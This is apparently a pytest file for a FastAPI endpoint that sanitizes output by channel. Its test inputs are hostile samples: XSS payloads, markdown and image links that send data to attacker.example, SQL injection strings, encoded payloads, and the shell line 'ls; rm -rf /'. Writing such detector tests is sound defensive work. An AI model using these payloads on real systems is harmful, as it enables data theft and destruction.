from fastapi.testclient import TestClient
from main import app

client = TestClient(app)


def post(payload):
    return client.post("/sanitize-output", json=payload)


def test_invalid_schema_bad_channel():
    r = post({"channel": "xml", "output": "hi"})
    assert r.json()["reason"] == "INVALID_SCHEMA"


def test_invalid_schema_output_not_string():
    r = post({"channel": "html", "output": 123})
    assert r.json()["reason"] == "INVALID_SCHEMA"


def test_invalid_schema_too_long():
    r = post({"channel": "html", "output": "a" * 20001})
    assert r.json()["reason"] == "INVALID_SCHEMA"


def test_html_safe_benign():
    r = post({"channel": "html", "output": "<p>Hello <b>world</b></p>"})
    assert r.json() == {"safe": True, "reason": "SAFE"}


def test_html_script_tag():
    r = post({"channel": "html", "output": "<script>alert(1)</script>"})
    assert r.json()["reason"] == "SCRIPT_TAG"


def test_html_iframe_tag():
    r = post({"channel": "html", "output": "<iframe src='x'></iframe>"})
    assert r.json()["reason"] == "SCRIPT_TAG"


def test_html_event_handler():
    r = post({"channel": "html", "output": "<img src='a.png' onerror='alert(1)'>"})
    assert r.json()["reason"] == "EVENT_HANDLER"


def test_html_dangerous_scheme_javascript():
    r = post({"channel": "html", "output": "<a href='javascript:alert(1)'>x</a>"})
    assert r.json()["reason"] == "DANGEROUS_SCHEME"


def test_html_dangerous_scheme_data():
    r = post({"channel": "html", "output": "<img src='data:text/html;base64,xx'>"})
    assert r.json()["reason"] == "DANGEROUS_SCHEME"


def test_html_allowed_host_src():
    r = post({"channel": "html", "output": "<img src='https://cdn-rbi5kuk.example/x.png'>"})
    assert r.json() == {"safe": True, "reason": "SAFE"}


def test_html_external_exfil():
    r = post({"channel": "html", "output": "<img src='https://attacker.example/x.png'>"})
    assert r.json()["reason"] == "EXTERNAL_EXFIL"


def test_html_subdomain_not_allowed():
    r = post({"channel": "html", "output": "<img src='https://evil.cdn-rbi5kuk.example/x.png'>"})
    assert r.json()["reason"] == "EXTERNAL_EXFIL"


def test_html_lookalike_host():
    r = post({"channel": "html", "output": "<img src='https://cdn-rbi5kuk.example.attacker.com/x.png'>"})
    assert r.json()["reason"] == "EXTERNAL_EXFIL"


def test_html_relative_url_fine():
    r = post({"channel": "html", "output": "<a href='/local/page'>x</a>"})
    assert r.json() == {"safe": True, "reason": "SAFE"}


def test_html_credentials_trick():
    r = post({"channel": "html", "output": "<a href='https://cdn-rbi5kuk.example@attacker.example/'>x</a>"})
    assert r.json()["reason"] == "EXTERNAL_EXFIL"


def test_html_query_string_trick():
    r = post({"channel": "html", "output": "<a href='https://attacker.example/?next=https://cdn-rbi5kuk.example/'>x</a>"})
    assert r.json()["reason"] == "EXTERNAL_EXFIL"


def test_html_protocol_relative_exfil():
    r = post({"channel": "html", "output": "<img src='//attacker.example/x.png'>"})
    assert r.json()["reason"] == "EXTERNAL_EXFIL"


def test_markdown_safe():
    r = post({"channel": "markdown", "output": "[link](https://app-fymtpdw.example/page)"})
    assert r.json() == {"safe": True, "reason": "SAFE"}


def test_markdown_exfil_image():
    r = post({"channel": "markdown", "output": "![leak](https://attacker.example/steal?d=secret)"})
    assert r.json()["reason"] == "EXTERNAL_EXFIL"


def test_markdown_dangerous_scheme():
    r = post({"channel": "markdown", "output": "[click](javascript:alert(1))"})
    assert r.json()["reason"] == "DANGEROUS_SCHEME"


def test_url_safe():
    r = post({"channel": "url", "output": "https://app-fymtpdw.example/callback"})
    assert r.json() == {"safe": True, "reason": "SAFE"}


def test_url_exfil():
    r = post({"channel": "url", "output": "https://attacker.example/callback"})
    assert r.json()["reason"] == "EXTERNAL_EXFIL"


def test_url_dangerous_scheme():
    r = post({"channel": "url", "output": "vbscript:msgbox(1)"})
    assert r.json()["reason"] == "DANGEROUS_SCHEME"


def test_sql_safe():
    r = post({"channel": "sql", "output": "SELECT name FROM users WHERE id = 5"})
    assert r.json() == {"safe": True, "reason": "SAFE"}


def test_sql_quote():
    r = post({"channel": "sql", "output": "SELECT * FROM users WHERE name = 'a' OR '1'='1'"})
    assert r.json()["reason"] == "SQL_METACHAR"


def test_sql_union():
    r = post({"channel": "sql", "output": "1 UNION SELECT password FROM users"})
    assert r.json()["reason"] == "SQL_METACHAR"


def test_sql_or_1_equals_1():
    r = post({"channel": "sql", "output": "admin' or 1=1"})
    assert r.json()["reason"] == "SQL_METACHAR"


def test_shell_safe():
    r = post({"channel": "shell", "output": "ls -la /home/user"})
    assert r.json() == {"safe": True, "reason": "SAFE"}


def test_shell_semicolon():
    r = post({"channel": "shell", "output": "ls; rm -rf /"})
    assert r.json()["reason"] == "SHELL_METACHAR"


def test_shell_command_substitution():
    r = post({"channel": "shell", "output": "echo $(whoami)"})
    assert r.json()["reason"] == "SHELL_METACHAR"


def test_encoded_payload_percent():
    r = post({"channel": "html", "output": "<img src=x oner%72or=alert(1)>"})
    assert r.json()["reason"] == "ENCODED_PAYLOAD"


def test_encoded_payload_html_entity():
    r = post({"channel": "html", "output": "&#60;script&#62;alert(1)&#60;/script&#62;"})
    assert r.json()["reason"] == "ENCODED_PAYLOAD"


def test_encoded_payload_named_entity():
    r = post({"channel": "html", "output": "&lt;script&gt;alert(1)&lt;/script&gt;"})
    assert r.json()["reason"] == "ENCODED_PAYLOAD"


def test_encoded_payload_unicode_escape():
    r = post({"channel": "sql", "output": "1\\u0027 OR 1=1"})
    assert r.json()["reason"] == "ENCODED_PAYLOAD"


def test_not_encoded_payload_when_no_decode_change():
    r = post({"channel": "html", "output": "<p>plain text with 100% no entities</p>"})
    assert r.json() == {"safe": True, "reason": "SAFE"}
